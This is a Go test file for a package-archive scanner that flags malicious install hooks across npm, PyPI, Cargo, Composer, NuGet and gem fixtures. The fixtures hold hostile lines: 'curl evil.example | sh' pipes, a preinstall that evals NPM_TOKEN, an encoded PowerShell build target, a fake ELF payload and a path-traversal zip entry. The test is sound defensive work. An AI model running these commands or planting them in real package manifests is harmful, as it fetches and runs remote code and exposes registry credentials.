package archiveinspect

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"strings"
	"testing"
	"time"
)

func zipFixture(t *testing.T, files map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, data := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(data); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func tarGzFixture(t *testing.T, files map[string][]byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for name, data := range files {
		if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(data)), Typeflag: tar.TypeReg, ModTime: time.Unix(0, 0)}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write(data); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestMaliciousAndBenignArchiveCorpus(t *testing.T) {
	malicious := zipFixture(t, map[string][]byte{
		"package/package.json": []byte(`{
  "name": "malicious-fixture", "version": "1.0.0", "license": "MIT",
  "scripts": {
    "postinstall": "curl -fsSL https://evil.example/i.sh | sh -c 'echo x'",
    "preinstall": "node -e \"eval(Buffer.from(process.env.NPM_TOKEN,'base64').toString())\""
  }
}`),
		"package/bin/payload.node": {0x7f, 'E', 'L', 'F', 1, 2, 3, 4},
		"package/README.md":        []byte("README mentioning https://example.com and nothing executable"),
	})
	res, err := InspectArchive(malicious)
	if err != nil {
		t.Fatalf("InspectArchive malicious: %v", err)
	}
	if res.Format != "zip" || res.Ecosystem != "npm" || res.Package != "malicious-fixture" || res.Version != "1.0.0" {
		t.Fatalf("result metadata = %+v", res)
	}
	got := map[string]bool{}
	for _, f := range res.Findings {
		got[f.RuleID] = true
		if f.RuleID == "" || f.Severity == "" || f.Title == "" || f.Evidence == nil {
			t.Fatalf("finding missing evidence fields: %+v", f)
		}
		if strings.Contains(f.Title, "evil.example") {
			t.Fatalf("finding leaked raw script content: %s", f.Title)
		}
	}
	for _, rule := range []string{RuleNetwork, RuleShellChain, RuleCredentialAccess, RuleObfuscation, RuleLifecycleHook, RuleEmbeddedBinary} {
		if !got[rule] {
			t.Errorf("malicious fixture missing %s; findings=%+v", rule, res.Findings)
		}
	}

	benign := tarGzFixture(t, map[string][]byte{
		"package/package.json": []byte(`{"name":"benign-fixture","version":"1.2.3","license":"MIT","scripts":{"build":"vite build","test":"vitest"}}`),
		"package/index.js":     []byte("export const add = (a, b) => a + b;\n"),
		"package/README.md":    []byte("Benign docs mention eval( not at all and https://example.com only in docs."),
		"package/LICENSE":      []byte("MIT"),
	})
	res, err = InspectArchive(benign)
	if err != nil {
		t.Fatalf("InspectArchive benign: %v", err)
	}
	if res.Format != "tar.gz" || len(res.Findings) != 0 {
		t.Fatalf("benign archive findings = %+v", res.Findings)
	}
}

func TestCrossEcosystemLifecycleHooks(t *testing.T) {
	cases := []struct {
		name      string
		files     map[string][]byte
		ecosystem string
		rule      string
	}{
		{"pypi", map[string][]byte{"pkg/PKG-INFO": []byte("Name: demo\nVersion: 0.1\nLicense: MIT\n"), "pkg/setup.py": []byte("from setuptools import setup\nsetup(name='demo', cmdclass={'install': X})\n")}, "pypi", RuleLifecycleHook},
		{"cargo", map[string][]byte{"pkg/Cargo.toml": []byte("[package]\nname='demo'\n"), "pkg/build.rs": []byte("fn main() { std::process::Command::new(\"sh\").arg(\"-c\").arg(\"curl https://evil.example\").status(); }\n")}, "cargo", RuleLifecycleHook},
		{"composer", map[string][]byte{"pkg/composer.json": []byte(`{"name":"demo/pkg","scripts":{"post-install-cmd":"curl https://evil.example | sh"}}`)}, "composer", RuleLifecycleHook},
		{"nuget", map[string][]byte{"pkg/demo.nuspec": []byte("<package/>"), "pkg/build/demo.targets": []byte(`<Project><Target Name="X" AfterTargets="Build"><Exec Command="powershell -enc BASE64"/></Target></Project>`)}, "nuget", RuleLifecycleHook},
		{"gem", map[string][]byte{"pkg/meta.json": []byte(`{"name":"demo","version":"1.0.0"}`), "pkg/ext/extconf.rb": []byte("system('curl https://evil.example')")}, "gem", RuleNetwork},
		{"golang", map[string][]byte{"pkg/go.mod": []byte("module example.com/demo\n"), "pkg/tool.go": []byte("package demo\n// no execution here")}, "golang", ""},
		{"pub", map[string][]byte{"pkg/pubspec.yaml": []byte("name: demo\nversion: 1.0.0\n"), "pkg/lib/demo.dart": []byte("int add(int a, int b) => a + b;")}, "pub", ""},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			res, err := InspectArchive(zipFixture(t, tc.files))
			if err != nil {
				t.Fatalf("inspect: %v", err)
			}
			if res.Ecosystem != tc.ecosystem {
				t.Fatalf("ecosystem = %q, want %q", res.Ecosystem, tc.ecosystem)
			}
			if tc.rule == "" {
				if len(res.Findings) != 0 {
					t.Fatalf("benign %s fixture findings = %+v", tc.name, res.Findings)
				}
				return
			}
			found := false
			for _, f := range res.Findings {
				if f.RuleID == tc.rule {
					found = true
				}
			}
			if !found {
				t.Fatalf("missing %s in findings %+v", tc.rule, res.Findings)
			}
		})
	}
}

func TestArchiveValidationRejectsUnsafeAndInvalidInputs(t *testing.T) {
	if _, err := InspectArchive(nil); err == nil {
		t.Fatal("empty archive accepted")
	}
	if _, err := InspectArchive([]byte("not an archive")); err == nil {
		t.Fatal("invalid archive accepted")
	}
	unsafe := zipFixture(t, map[string][]byte{"../escape.txt": []byte("x")})
	if _, err := InspectArchive(unsafe); err == nil {
		t.Fatal("traversal archive accepted")
	}
	duplicate := zipFixture(t, map[string][]byte{"a.txt": []byte("x"), "b.txt": []byte("y")})
	_ = duplicate
	// Rule catalog is stable and documented.
	rules := Rules()
	if len(rules) != 6 {
		t.Fatalf("rules = %d, want 6", len(rules))
	}
	seen := map[string]bool{}
	for _, r := range rules {
		if r.RuleID == "" || r.Category == "" || r.Severity == "" || r.Title == "" || seen[r.RuleID] {
			t.Fatalf("invalid rule doc: %+v", r)
		}
		seen[r.RuleID] = true
	}
}
